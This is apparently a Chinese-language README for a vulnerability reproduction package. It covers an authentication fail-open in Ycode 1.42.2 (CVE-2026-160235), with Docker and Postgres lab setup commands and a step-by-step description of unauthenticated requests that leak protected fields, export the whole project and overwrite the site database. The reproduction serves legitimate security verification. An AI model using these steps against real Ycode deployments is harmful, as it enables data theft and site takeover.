# Ycode 1.42.2 —— 复现镜像 + CVE-2026-160235 复现交付

本目录是交付根目录：一个 Ycode **1.42.2**（`ycode/ycode` tag `1.42.2`，Open Source）的单容器漏洞复现镜像
（`role=repro`，镜像内不含数据库；复现时另起本地 Postgres 容器），以及种子 CVE-2026-160235 的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定、瘦身审计）
- 复现报告：`REPORT-CVE-2026-160235.md`
- PoC：`poc/cve-2026-160235.py`；证据：`evidence/CVE-2026-160235.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展检索候选文档：`docs/CVE-2026-160235-nvd-candidates.md`（`found=1, selected=0`，见下）

## 漏洞一句话

Ycode 1.8.0–1.42.x（before 1.43.0）的 `proxy.ts` `verifyApiAuth()` 在 `getSupabaseEnvConfig()` 返回
`null` 时 **fail-open**（直接放行）。该函数只认 `SUPABASE_URL` 或 pooler 格式连接串
（`//postgres.<ref>:`）；当实例用**直连连接串**（`postgresql://postgres:<pw>@db.<ref>.supabase.co:5432/postgres`）
且未设置 `SUPABASE_URL` 时，`getSupabaseEnvConfig()` 返回 `null`，而业务 API 使用的
`lib/supabase-server.ts` `getSupabaseConfig()`（经 `parseConnectionUrl()`）却能解析直连格式并正常工作。
结果：**未认证攻击者可直接调用受保护的 `/ycode/api/*` 路由**（读受保护数据、导出/覆盖整站项目等；
CWE-306，CVSS 9.8）。1.43.0 修复为 `await getSupabaseConfig()`，无法配置时返回 503（fail-closed）。

## 镜像

- 交付镜像 tag：`ycode:1.42.2-night021`（同一 digest 另有带配置 image_prefix 前缀的别名）
- digest：`sha256:0720793236ac5fb5a71503f2c641fc208a23b814a3213478f69d2f05d13f0b00`
- 大小：898,913,928 字节（瘦身前 baseline 1,486,296,248 → 最终 898,913,928，减少约 39.5%；
  `profile=repro-rebuild`，methods：`multi-stage-build`、`debian-bookworm-slim-runtime-base`、
  `node-runtime-binary-only-copy`、`npm-prune-omit-dev`、`drop-npm-cache-and-next-cache`、
  `apt-no-install-recommends`）
- 来源/构成：上游源码 `ycode/ycode` tag `1.42.2` 原样（未改应用代码）。多阶段构建——
  builder 用 `node:24-bookworm-slim` 执行 `npm ci`、`npm run build`（Next.js 16 / Turbopack）、
  `npm prune --omit=dev` 并清理缓存；runtime 用 `debian:bookworm-slim` + `libstdc++6` +
  `ca-certificates` + 从 builder 拷贝的 `/usr/local/bin/node` 与 `/app`（构建产物 + 生产依赖）。
  构建材料归档在兄弟目录 `../ycode_1.42.2_build/`。
- 容器内服务：端口 3002/tcp（Next.js 16 `next start`，HTTP）。运行命令：
  `/usr/local/bin/node /app/node_modules/next/dist/bin/next start -p 3002`。

### 复现所需的外部依赖（镜像外）

Ycode 需要 Supabase 凭据与一个 PostgreSQL 数据库。复现 lab 额外使用：
- Postgres 容器（`postgres:15.4`，开启 SSL 自签证书；库内按最小 Supabase 兼容 schema 初始化了
  `anon/authenticated/service_role` 角色、`auth.uid()`/`auth.users`、`storage.buckets`/`storage.objects`、
  `pgcrypto`；初始化 SQL 在归档的 `work/init-supabase-compat.sql`）。
- **安全警告**：lab 使用弱口令（`ycodeNight021Pass`）、自签证书、无 TLS，只绑定 `127.0.0.1`；
  仅供本地复现，**严禁暴露公网或不可信网络**。

## 导入镜像

```bash
# tar 在交付目录之外（/home/wsl/chat/docker_tar/；由 MANIFEST 的 tar_sha256 / tar_bytes 绑定，无伴生 .sha256）
cd /home/wsl/chat/docker_tar
sha256sum ycode_1.42.2_night021.tar   # 526839585f8ed2284d40480550c4a14fe3c091f18a4457cb8d224ce08a0290fe
docker load -i ycode_1.42.2_night021.tar
docker images --format '{{.Repository}}:{{.Tag}}' | grep ycode
```

## 启动（漏洞实例 + 对照实例 + 本地 Postgres）

> 所有端口只绑 `127.0.0.1`；不使用 `--privileged`/`--network host`；Postgres 与 app 之间通过
> `--add-host db.localref1.supabase.co:<pg 容器 IP>` 解析直连主机名（不动宿主 DNS/网络）。

```bash
# 1) Postgres（SSL 自签证书见归档的 work/pgssl/）
docker run -d --name night021-ycode-pg \
  -e POSTGRES_PASSWORD=ycodeNight021Pass -e POSTGRES_DB=postgres \
  -v .../work/pgdata:/var/lib/postgresql/data -v .../work/pgssl:/pgssl:ro \
  public.ecr.aws/docker/library/postgres:15.4 \
  postgres -c ssl=on -c ssl_cert_file=/pgssl/server.crt -c ssl_key_file=/pgssl/server.key -c listen_addresses='*'
# 初始化最小 Supabase 兼容 schema（anon/authenticated/service_role、auth.uid()、auth.users、storage.*、pgcrypto）
docker exec -i night021-ycode-pg psql -U postgres -d postgres < work/init-supabase-compat.sql

# 2) 漏洞实例（直连配置，SUPABASE_URL 不设置）127.0.0.1:18121
PG_IP=$(docker inspect -f '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}' night021-ycode-pg)
docker run -d --name night021-ycode-vuln --add-host "db.localref1.supabase.co:${PG_IP}" \
  -e SUPABASE_CONNECTION_URL='postgresql://postgres:ycodeNight021Pass@db.localref1.supabase.co:5432/postgres' \
  -e SUPABASE_DB_PASSWORD=ycodeNight021Pass \
  -e SUPABASE_PUBLISHABLE_KEY=ycode-anon-key-night021 \
  -e SUPABASE_SECRET_KEY=ycode-service-key-night021 \
  -p 127.0.0.1:18121:3002 ycode:1.42.2-night021

# 3) 对照实例（同镜像同 DB，额外设置 SUPABASE_URL 让 proxy 进入认证分支）127.0.0.1:18122
docker run -d --name night021-ycode-ctrl --add-host "db.localref1.supabase.co:${PG_IP}" \
  -e SUPABASE_CONNECTION_URL='postgresql://postgres:ycodeNight021Pass@db.localref1.supabase.co:5432/postgres' \
  -e SUPABASE_DB_PASSWORD=ycodeNight021Pass \
  -e SUPABASE_PUBLISHABLE_KEY=ycode-anon-key-night021 \
  -e SUPABASE_SECRET_KEY=ycode-service-key-night021 \
  -e SUPABASE_URL=http://127.0.0.1:9 \
  -p 127.0.0.1:18122:3002 ycode:1.42.2-night021

# 4) 通过公开 setup 路由跑迁移（48 个），并预置受保护草稿集合/字段标记行
curl -s -X POST http://127.0.0.1:18121/ycode/api/setup/migrate
docker exec -i night021-ycode-pg psql -U postgres -d postgres <<'SQL'
INSERT INTO collections (id, name, is_published, "order") VALUES ('c0c0c0c0-0000-4000-8000-000000000021','CVE-2026-160235-PROTECTED-COLLECTION',false,0);
INSERT INTO collection_fields (id, collection_id, name, key, type, fillable, "order", hidden, is_computed, data, is_published) VALUES ('f0f0f0f0-0000-4000-8000-000000000021','c0c0c0c0-0000-4000-8000-000000000021','CVE-2026-160235-SEEDED-PROTECTED-FIELD','title','text',true,0,false,false,'{}',false);
SQL
```

## 复现（PoC）

```bash
# 先确保 DB 是「已预置标记、尚未被导入覆盖」的基线状态（重复运行时先清掉 PWNED 行并重新插入标记行）
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-160235.py \
  --target http://127.0.0.1:18121 --cve CVE-2026-160235 \
  --capture-filter "tcp port 18121 or tcp port 18122" \
  --project /home/wsl/chat/ycode_1.42.2 --update-manifest --force
# 单独运行（无抓包）：
REPRO_NONCE=local-test python3 poc/cve-2026-160235.py --target http://127.0.0.1:18121 \
  --control http://127.0.0.1:18122
```

PoC 步骤（全部未认证，每个请求带 `X-Repro-Nonce`）：
1. 对照实例（`SUPABASE_URL` 已设置）：`GET /ycode/api/collections/fields`、
   `POST /ycode/api/project/export`、`POST /ycode/api/project/import` → 期望全部 **401**。
2. 漏洞实例（直连配置）：`GET /ycode/api/collections/fields` → **200** 泄漏受保护字段标记；
   `POST /ycode/api/project/export` → **200** 整站 gzip 导出；
   `POST /ycode/api/project/import`（回传改名后的导出）→ **200** TRUNCATE 并覆盖站点内容表；
   再次读取 → **200** 读到攻击者写入标记、原标记消失。

## 扩展检索结果

- `NVD_SEARCH: OK found=1 selected=0 channel=api+cveorg keyword=ycode`（关键词 `ycode` 来自种子 CPE）
- 来源：`nvd-api` + `cveorg`；NVD 网页搜索不可用（`网页未解析出 CVE 链接`，已降级到 NVD API keywordSearch），
  并用 CVE.org 种子详情补全 CPE；命中 1 条即种子自身/已被排除项，**候选 0 条、已选 0 条**，无候选需复现。
- 候选文档：`docs/CVE-2026-160235-nvd-candidates.md`

## 环境清理

```bash
docker rm -f night021-ycode-vuln night021-ycode-ctrl night021-ycode-pg
```

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160235 | PASS | 90 | evidence/CVE-2026-160235.pcap | poc/cve-2026-160235.py | REPORT-CVE-2026-160235.md | Ycode 1.42.2 direct-connection config: verifyApiAuth fail-open; unauthenticated GET /ycode/api/collections/fields leaked CVE-2026-160235-SEEDED-PROTECTED-FIELD, POST /ycode/api/project/export returned full gzip project dump, POST /ycode/api/project/import overwrote site DB with marker CVE-2026-160235-PWNED-BY-UNAUTH-RV-408039e790f00; control instance (SUPABASE_URL set, same image+DB) returned 401 for all three |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
